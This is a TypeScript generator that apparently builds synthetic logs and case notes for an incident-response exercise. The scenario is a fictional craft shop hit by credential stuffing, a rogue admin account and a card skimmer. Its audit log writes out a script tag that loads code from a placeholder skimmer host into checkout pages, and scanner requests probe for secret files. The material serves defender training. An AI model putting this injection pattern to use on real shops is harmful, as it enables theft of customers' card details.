// Evidence for "Someone is in the shop admin".
//
// Two and a half days of a small fictional online shop, Duka Crafts: the web
// server's access log, the shop's admin login and audit logs, and its order
// log. Domains end in .example and public IPs come from the documentation
// ranges.

import { GenLog, clock, fileOf, rng } from '../gen';

export const SITE = 'dukacrafts.example';
export const VICTIM = `wanjiku@${SITE}`;
export const OWNER = `otieno@${SITE}`;
export const ATTACK_IP = '203.0.113.121';
export const RETURN_IP = '198.51.100.150';
export const OFFICE_IP = '192.0.2.80';
export const NEW_ADMIN = 'support-team';
export const SKIMMER_HOST = 'cdn-stats.example';
export const BOT_UA = 'python-requests/2.31.0';

/** Days are counted from Tuesday Dec 8 2026. */
export const C = clock(2026, 12, 8);
const { at } = C;
export const SUCCESS = at(0, 2, 31, 47);
export const INJECT = at(0, 2, 38, 44);
const START = at(0, 0, 0, 5);
const END = at(2, 9, 30);

type Kind = 'nginx' | 'auth' | 'audit' | 'orders';
export interface ShopEvidence {
  files: Record<string, string>;
  logs: GenLog<Kind>[];
}

const MONTHS = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
const clf = (t: number) => {
  const d = new Date(C.ms(t));
  const p = (n: number) => String(n).padStart(2, '0');
  return `${p(d.getUTCDate())}/${MONTHS[d.getUTCMonth()]}/${d.getUTCFullYear()}:${p(d.getUTCHours())}:${p(d.getUTCMinutes())}:${p(d.getUTCSeconds())} +0000`;
};

let cached: ShopEvidence | null = null;
let facts = { stuffingAttempts: 0, ordersSinceInject: 0, stuffingIps: 0 };
export function countedFacts() {
  getEvidence();
  return facts;
}

export function getEvidence(): ShopEvidence {
  if (cached) return cached;
  const { rnd, int, pick } = rng(20261208);
  const logs: GenLog<Kind>[] = [];
  const web = (t: number, ip: string, method: string, path: string, status: number, bytes: number, ref: string, ua: string) =>
    logs.push({ kind: 'nginx', t, raw: `${ip} - - [${clf(t)}] "${method} ${path} HTTP/1.1" ${status} ${bytes} "${ref}" "${ua}"` });
  const app = (kind: Kind, t: number, proc: string, body: string) => logs.push({ kind, t, raw: `${C.iso(t)} ${proc}: ${body}` });

  const UAS = [
    'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (Linux; Android 14; SM-A546E) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Mobile Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Safari/605.1.15',
  ];
  const ADMIN_UA = UAS[2];
  const products = ['kiondo-basket-large', 'maasai-beaded-bracelet', 'soapstone-elephant', 'kikoy-beach-wrap', 'sisal-coaster-set', 'brass-cuff', 'wooden-salad-servers', 'batik-wall-hanging'];
  const customerIp = () => `${pick(['192.0.2', '198.51.100', '203.0.113'])}.${int(1, 99)}`;
  let order = 10480;
  let ordersAfter = 0;

  // ── Shoppers ──
  for (let t = START + int(0, 300); t < END; ) {
    const hour = Math.floor((t % 86400) / 3600);
    const busy = hour >= 7 && hour <= 22;
    const ip = customerIp();
    const ua = pick(UAS);
    const p = pick(products);
    web(t, ip, 'GET', '/', 200, int(18000, 24000), '-', ua);
    web(t + 4, ip, 'GET', `/products/${p}`, 200, int(9000, 15000), `https://${SITE}/`, ua);
    if (rnd() < 0.3) web(t + int(20, 60), ip, 'POST', '/cart/add', 302, 0, `https://${SITE}/products/${p}`, ua);
    if (rnd() < 0.12) {
      const tc = t + int(60, 200);
      web(tc, ip, 'GET', '/checkout', 200, int(11000, 13000), `https://${SITE}/cart`, ua);
      web(tc + int(40, 120), ip, 'POST', '/checkout/pay', 302, 0, `https://${SITE}/checkout`, ua);
      const amount = int(1200, 18000);
      app('orders', tc + 130, 'shop-orders', `event=order_paid order_id=DK-${order++} amount_kes=${amount} card=${pick(['visa', 'mastercard'])}_****${int(1000, 9999)} src_ip=${ip}`);
      if (tc + 130 > INJECT) ordersAfter++;
    }
    t += busy ? int(60, 420) : int(400, 1800);
  }
  // Googlebot (red herring: lots of requests, all harmless).
  for (let t = START + 900; t < END; t += int(900, 2400))
    web(t, '192.0.2.200', 'GET', pick(['/', ...products.map(p => `/products/${p}`), '/robots.txt', '/sitemap.xml']), 200, int(3000, 20000), '-', 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)');
  // Scanners probing for software the shop does not run (red herring: 404s).
  for (let i = 0; i < 70; i++) {
    const t = int(START, END);
    web(t, `198.51.100.${int(200, 230)}`, 'GET', pick(['/wp-login.php', '/.env', '/xmlrpc.php', '/phpmyadmin/', '/.git/config', '/wp-admin/']), 404, 162, '-', pick(['Mozilla/5.0 zgrab/0.x', 'curl/8.4.0', 'Go-http-client/1.1']));
  }

  // ── Real admins ──
  const adminLogin = (t: number, user: string) => {
    web(t, OFFICE_IP, 'GET', '/admin/login', 200, 4210, '-', ADMIN_UA);
    web(t + 9, OFFICE_IP, 'POST', '/admin/login', 302, 0, `https://${SITE}/admin/login`, ADMIN_UA);
    app('auth', t + 9, 'shop-auth', `event=admin_login result=success username=${user} src_ip=${OFFICE_IP} ua="${ADMIN_UA}"`);
    for (let i = 0; i < int(4, 9); i++) web(t + 20 + i * int(40, 300), OFFICE_IP, 'GET', pick(['/admin/dashboard', '/admin/orders', '/admin/products', '/admin/orders?status=paid']), 200, int(6000, 30000), `https://${SITE}/admin/dashboard`, ADMIN_UA);
  };
  for (const day of [0, 1, 2]) {
    adminLogin(at(day, 8, int(30, 50), int(0, 59)), OWNER);
    if (day < 2) adminLogin(at(day, 9, int(0, 20), int(0, 59)), VICTIM);
    if (day < 2) adminLogin(at(day, 14, int(0, 50), int(0, 59)), OWNER);
  }
  app('auth', at(1, 9, 1, 3), 'shop-auth', `event=admin_login result=failure reason=bad_password username=${VICTIM} src_ip=${OFFICE_IP} ua="${ADMIN_UA}"`);
  app('audit', at(0, 10, 15, 22), 'shop-audit', `event=setting_changed actor=${OWNER} src_ip=${OFFICE_IP} setting=shipping.flat_rate_kes old="350" new="400"`);
  app('audit', at(1, 15, 2, 9), 'shop-audit', `event=product_updated actor=${OWNER} src_ip=${OFFICE_IP} product=soapstone-elephant field=price_kes old="2400" new="2600"`);

  // ── Credential stuffing: one or two tries per username, from many addresses ──
  const leakedEmails = Array.from({ length: 380 }, (_, i) => `${pick(['john', 'mary', 'peter', 'jane', 'ali', 'faith', 'sam', 'grace', 'kevin', 'lucy', 'admin', 'info', 'sales', 'shop'])}${i}@${pick(['mail.example', 'inbox.example', 'webmail.example', SITE])}`);
  leakedEmails.splice(301, 0, VICTIM);
  const ips = Array.from({ length: 45 }, (_, i) => `203.0.113.${100 + i}`);
  let t = at(0, 1, 10, 3);
  let attempts = 0;
  for (const email of leakedEmails) {
    const tries = email === VICTIM ? 1 : rnd() < 0.25 ? 2 : 1;
    for (let k = 0; k < tries; k++) {
      const ip = email === VICTIM ? ATTACK_IP : pick(ips);
      const ok = email === VICTIM;
      const tt = ok ? SUCCESS : t;
      web(tt, ip, 'POST', '/admin/login', ok ? 302 : 401, ok ? 0 : 1840, '-', BOT_UA);
      app('auth', tt, 'shop-auth', `event=admin_login result=${ok ? 'success' : 'failure'}${ok ? '' : ` reason=${email.endsWith(SITE) ? 'bad_password' : 'unknown_user'}`} username=${email} src_ip=${ip} ua="${BOT_UA}"`);
      attempts++;
      if (!ok) t += int(6, 22);
    }
  }
  // Inside the admin panel.
  const A = (tt: number, method: string, path: string, status = 200, bytes = 9000) => web(tt, ATTACK_IP, method, path, status, bytes, `https://${SITE}/admin/dashboard`, BOT_UA);
  A(SUCCESS + 2, 'GET', '/admin/dashboard', 200, 18233);
  A(at(0, 2, 32, 30), 'GET', '/admin/users');
  A(at(0, 2, 33, 12), 'GET', '/admin/settings');
  A(at(0, 2, 35, 10), 'POST', '/admin/users', 302, 0);
  app('audit', at(0, 2, 35, 10), 'shop-audit', `event=user_created actor=${VICTIM} src_ip=${ATTACK_IP} new_user=${NEW_ADMIN} role=admin email=support-team@inbox.example`);
  A(at(0, 2, 37, 2), 'GET', '/admin/settings/checkout');
  A(INJECT, 'POST', '/admin/settings/checkout', 302, 0);
  app('audit', INJECT, 'shop-audit', `event=setting_changed actor=${VICTIM} src_ip=${ATTACK_IP} setting=checkout.footer_scripts old="" new="<script src='https://${SKIMMER_HOST}/jq.min.js'></script>"`);
  A(at(0, 2, 40, 1), 'GET', '/admin/logout', 302, 0);
  app('auth', at(0, 2, 40, 1), 'shop-auth', `event=admin_logout username=${VICTIM} src_ip=${ATTACK_IP}`);
  // Coming back with the new account.
  const R = (tt: number, method: string, path: string, status = 200) => web(tt, RETURN_IP, method, path, status, status === 200 ? 9000 : 0, '-', UAS[3]);
  R(at(1, 3, 12, 40), 'POST', '/admin/login', 302);
  app('auth', at(1, 3, 12, 40), 'shop-auth', `event=admin_login result=success username=${NEW_ADMIN} src_ip=${RETURN_IP} ua="${UAS[3]}"`);
  R(at(1, 3, 13, 5), 'GET', '/admin/settings/checkout');
  R(at(1, 3, 14, 30), 'GET', '/admin/orders?status=paid');

  logs.sort((a, b) => a.t - b.t || a.raw.localeCompare(b.raw));
  facts = { stuffingAttempts: attempts, ordersSinceInject: ordersAfter, stuffingIps: new Set(logs.filter(l => l.raw.includes(BOT_UA) && l.kind === 'auth').map(l => l.raw.match(/src_ip=(\S+)/)![1])).size };

  const files: Record<string, string> = {
    '/home/analyst/ticket.txt': [
      'INC-20688  P1 · Critical  Opened Thu Dec 10 2026, 09:30',
      'Reporter: Otieno Mbugua, owner, Duka Crafts',
      '',
      'Our card payment provider emailed this morning (copy in notes/). They say our',
      'shop is the one place 23 customers with fraud on their cards all used. We have',
      'not changed anything on the checkout. Please find out what is going on.',
      '',
      'SOC note: read-only copies of the web server log and the shop\'s own logs',
      '(admin logins, admin changes, paid orders), Tue 00:00 - Thu 09:30, are in',
      '/var/log.',
      '',
    ].join('\n'),
    '/home/analyst/notes/payment_provider_email.txt': [
      'From: risk@paykopa.example',
      'To: otieno@dukacrafts.example',
      'Subject: Common point of purchase alert - Duka Crafts',
      '',
      'Dear merchant,',
      '',
      'Our fraud team has linked 23 recent fraudulent card transactions to cards',
      `that were all used on ${SITE} on or after 8 December 2026. This pattern`,
      'usually means card details are being captured on the merchant\'s website.',
      '',
      'Please investigate urgently and confirm the date any compromise began.',
      '',
    ].join('\n'),
    '/home/analyst/notes/shop_admins.txt': [
      'Shop admin accounts                                     (from Otieno)',
      '',
      `${OWNER}     owner. Works from the office (${OFFICE_IP}).`,
      `${VICTIM}    store manager. Office, weekdays 9-5.`,
      '',
      'No MFA on the admin panel yet ("on the list").',
      '',
      'Breach check, done by Otieno on Dec 10 after the email:',
      `  ${VICTIM} appears in the "ShopperHub" breach (2025), which leaked`,
      '  email addresses and passwords. Wanjiku says she used the same password there.',
      '',
    ].join('\n'),
    '/var/log/nginx/access.log': fileOf(logs, 'nginx'),
    '/var/log/shop/admin_auth.log': fileOf(logs, 'auth'),
    '/var/log/shop/admin_audit.log': fileOf(logs, 'audit'),
    '/var/log/shop/orders.log': fileOf(logs, 'orders'),
  };
  cached = { files, logs };
  return cached;
}
